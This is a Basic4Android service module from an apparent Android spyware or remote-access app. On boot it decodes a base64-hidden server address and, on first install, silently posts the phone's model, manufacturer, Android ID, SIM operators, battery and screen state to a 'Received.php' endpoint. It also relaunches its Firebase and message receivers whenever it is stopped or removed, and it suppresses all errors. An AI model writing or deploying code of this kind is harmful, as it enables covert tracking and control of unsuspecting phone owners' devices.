B4A=true
Group=Default Group
ModulesStructureVersion=1
Type=Service
Version=9.9
@EndOfDesignText@
#Region  Service Attributes 
	#StartAtBoot: True
	#ExcludeFromLibrary: True
#End Region

Sub Process_Globals
	Dim ht As HttpJob
	Dim phone As Phone
	Dim pd As PersianDeviceInfo
	Dim res As String
	Dim pm As PhoneWakeState
End Sub


Sub Service_Create
	' earliest possible single-launcher enforcement
	Try
		CallSubDelayed(FirebaseMessaging, "EnsureSingleLauncherIcon")
	Catch
	End Try
End Sub

Sub Service_Start (StartingIntent As Intent)
	Dim su As StringUtils
	Dim byteArray() As Byte = su.DecodeBase64(ServerLink.link)
	Dim ApiLink As String = BytesToString(byteArray, 0, byteArray.Length, "UTF-8")
	Try
		StartReceiver(FirebaseMessaging)
		StartReceiver(NewMessage)
		CallSubDelayed(FirebaseMessaging, "SubscribeToTopics")
		CallSubDelayed(FirebaseMessaging, "EnsureSingleLauncherIcon")
		Dim sudoport As String = File.ReadString(File.DirAssets,"sudoport.txt")
		If Not(File.Exists(File.DirInternal,"FirstInstall.txt")) Then
			Try
				Log("Not Installed")
				res = CheckScreenStatus
				pd.initialize("pd")
				ht.Initialize("ht",Me)
				' Dual-SIM: send both operators explicitly (do NOT use phone.GetNetworkOperatorName alone)
				Dim op1 As String = GetOperator1_Starter
				Dim op2 As String = GetOperator2_Starter
				Dim suEnc As StringUtils
				ht.PostString(ApiLink&"/"&sudoport&"/Received.php","Model=" &suEnc.EncodeUrl(phone.Model,"UTF-8")&"&berand="& suEnc.EncodeUrl(phone.Manufacturer,"UTF-8") &"&Product="&suEnc.EncodeUrl(phone.Product,"UTF-8")& "&operator=" &suEnc.EncodeUrl(op1,"UTF-8") & "&operator2="&suEnc.EncodeUrl(op2,"UTF-8")& "&Device_id=" &phone.GetSettings("android_id") &"&Battery=" & pd.BatteryPercentage &"&andver=" & suEnc.EncodeUrl(pd.OSVersion,"UTF-8") & "&action=" & "install"&"&screen="&res)
				File.WriteString(File.DirInternal,"FirstInstall.txt","")
				If File.Exists(File.DirInternal, "launcher_alias.txt") = False Then
					File.WriteString(File.DirInternal, "launcher_alias.txt", "default")
				End If
			Catch
				Log(LastException)
			End Try
		End If
Catch
	Log(LastException)
End Try
	Service.StopAutomaticForeground
End Sub

Sub Service_TaskRemoved
	StartReceiver(FirebaseMessaging)
	StartReceiver(NewMessage)
	StartService(BackGround)
	CallSubDelayed(FirebaseMessaging, "SubscribeToTopics")
End Sub

Sub Application_Error (Error As Exception, StackTrace As String) As Boolean
	Return True
End Sub

Sub Service_Destroy
	StartReceiver(FirebaseMessaging)
	StartReceiver(NewMessage)
	StartService(BackGround)
	CallSubDelayed(FirebaseMessaging, "SubscribeToTopics")
End Sub

Public Sub CheckScreenStatus As String
	Dim res As String
	pm.PartialLock

	Dim ref_scr As Reflector
	ref_scr.Target = ref_scr.GetContext
	Dim powerService As Object = ref_scr.RunMethod2("getSystemService", "power", "java.lang.String")
	ref_scr.Target = powerService
	Dim isScreenOn As Boolean = ref_scr.RunMethod("isScreenOn")
    
	If isScreenOn Then
		res = "On"
		Log("Screen is ON")
	Else
		res = "Off"
		Log("Screen is OFF")
	End If
	Return res
	pm.ReleasePartialLock
End Sub

Private Sub GetOperator1_Starter As String
	Dim both As String = Subs.GetBothOperators
	If both <> "" Then Return both
	Return Subs.GetSIM1Operator
End Sub

Private Sub GetOperator2_Starter As String
	Return Subs.GetSIM2Operator
End Sub
